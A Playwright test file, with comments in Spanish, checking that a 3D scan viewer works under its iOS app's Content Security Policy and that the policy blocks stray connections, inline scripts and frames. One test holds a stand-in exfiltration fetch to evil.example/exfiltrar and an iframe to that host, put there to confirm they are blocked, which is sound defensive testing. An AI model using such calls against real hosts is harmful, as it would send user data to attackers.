import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { expect, test } from '@playwright/test';
import { API, SCAN_ID, mockBackend, paintedPixels } from './support.js';

// La política de contenido (CSP) que aplica la app iOS a las respuestas de su esquema propio
// (`scanit-viewer://app`) vive en `web/native/csp.txt`. Aquí se comprueba, en un Chromium real, que
// el visor funciona con ESA política (con `'self'` en lugar del esquema) y que bloquea lo demás.
const template = readFileSync(join(process.cwd(), 'native', 'csp.txt'), 'utf8').trim();
const csp = template.replaceAll('{{SELF}}', "'self'").replaceAll('{{API_ORIGIN}}', API);

test.use({ viewport: { width: 390, height: 844 }, hasTouch: true, isMobile: true });

async function openWithCsp(page) {
  await mockBackend(page);
  await page.route('http://127.0.0.1:4173/**', async (route) => {
    const response = await route.fetch();
    await route.fulfill({ response, headers: { ...response.headers(), 'content-security-policy': csp } });
  });
  await page.addInitScript(({ api, scan }) => {
    window.__SCANIT_CONFIG__ = { apiBaseUrl: api, scanId: scan, embedded: true };
    window.__violations = [];
    document.addEventListener('securitypolicyviolation', (e) => window.__violations.push(`${e.violatedDirective}|${e.blockedURI}`));
  }, { api: API, scan: SCAN_ID });
  await page.goto('/');
}

test('el visor funciona con la CSP de la app y no genera ninguna violación', async ({ page }) => {
  await openWithCsp(page);
  await expect(page.locator('[data-role="status"]')).toHaveAttribute('data-state', 'loaded');
  expect((await paintedPixels(page)).painted).toBeGreaterThan(500);
  expect(await page.evaluate(() => window.__violations)).toEqual([]);
});

test('la CSP bloquea conexiones a orígenes no previstos, scripts inline y marcos', async ({ page }) => {
  await openWithCsp(page);
  await expect(page.locator('[data-role="status"]')).toHaveAttribute('data-state', 'loaded');
  const result = await page.evaluate(async () => {
    const outcomes = {};
    await fetch('https://evil.example/exfiltrar').then(() => { outcomes.fetch = 'permitido'; }, () => { outcomes.fetch = 'bloqueado'; });
    await fetch('https://otro.r2.example.com/x').then(() => { outcomes.otherBucket = 'permitido'; }, () => { outcomes.otherBucket = 'bloqueado'; });
    const script = document.createElement('script');
    script.textContent = 'window.__inline = true';
    document.head.append(script);
    outcomes.inline = window.__inline === true ? 'ejecutado' : 'bloqueado';
    const frame = document.createElement('iframe');
    frame.src = 'https://evil.example/';
    document.body.append(frame);
    await new Promise((resolve) => setTimeout(resolve, 100));
    outcomes.violations = window.__violations.map((v) => v.split('|')[0]);
    return outcomes;
  });
  expect(result.fetch).toBe('bloqueado');
  expect(result.otherBucket).toBe('bloqueado');
  expect(result.inline).toBe('bloqueado');
  expect(result.violations).toEqual(expect.arrayContaining(['connect-src', 'script-src-elem']));
});

test('la navegación y las mediciones también funcionan bajo la CSP, sin violaciones', async ({ page }) => {
  await openWithCsp(page);
  await expect(page.locator('[data-role="status"]')).toHaveAttribute('data-state', 'loaded');
  await expect(page.locator('[data-role="mode-walk"]')).toBeEnabled();
  await page.getByRole('button', { name: 'Información del modelo' }).tap();
  await expect(page.locator('[data-role="measurement-list"] > li')).toHaveCount(7);
  await page.getByRole('button', { name: 'Información del modelo' }).tap();
  await expect(page.locator('.labels .label').first()).toBeVisible();
  await page.getByRole('button', { name: 'Medir' }).tap();
  await page.touchscreen.tap(120, 420);
  await page.touchscreen.tap(300, 430);
  await expect(page.locator('[data-role="measure-result"]')).toContainText('Distancia:');
  await page.getByRole('button', { name: 'Recorrido' }).tap();
  await page.waitForTimeout(500);
  expect(await page.evaluate(() => window.__violations)).toEqual([]);
});
